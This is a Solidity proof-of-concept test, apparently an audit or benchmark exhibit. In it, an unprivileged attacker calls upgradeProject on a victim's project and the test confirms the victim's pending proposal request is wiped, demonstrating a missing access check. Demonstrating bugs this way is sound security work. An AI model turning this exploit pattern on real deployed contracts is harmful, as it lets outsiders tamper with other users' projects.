// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = keccak256("victim-project");
        string memory rec = "base64RecParam";
        string memory url = "https://server.example";

        // Victim creates project + proposal request
        vm.prank(victim);
        bytes32 reqID = blueprint.createProjectIDAndProposalRequest(pid, rec, url);
        assertTrue(reqID != bytes32(0), "victim proposal failed");

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(pid);
        assertEq(beforeProposal, reqID, "proposal not recorded");

        // Attacker (unprivileged) calls upgradeProject on victim's project
        address attacker = address(0xCAFE);
        _attacker(attacker);
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject not callable by attacker");

        // Existing proposal request ID has been wiped
        (, bytes32 afterProposal,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal request ID was not invalidated");
    }
}
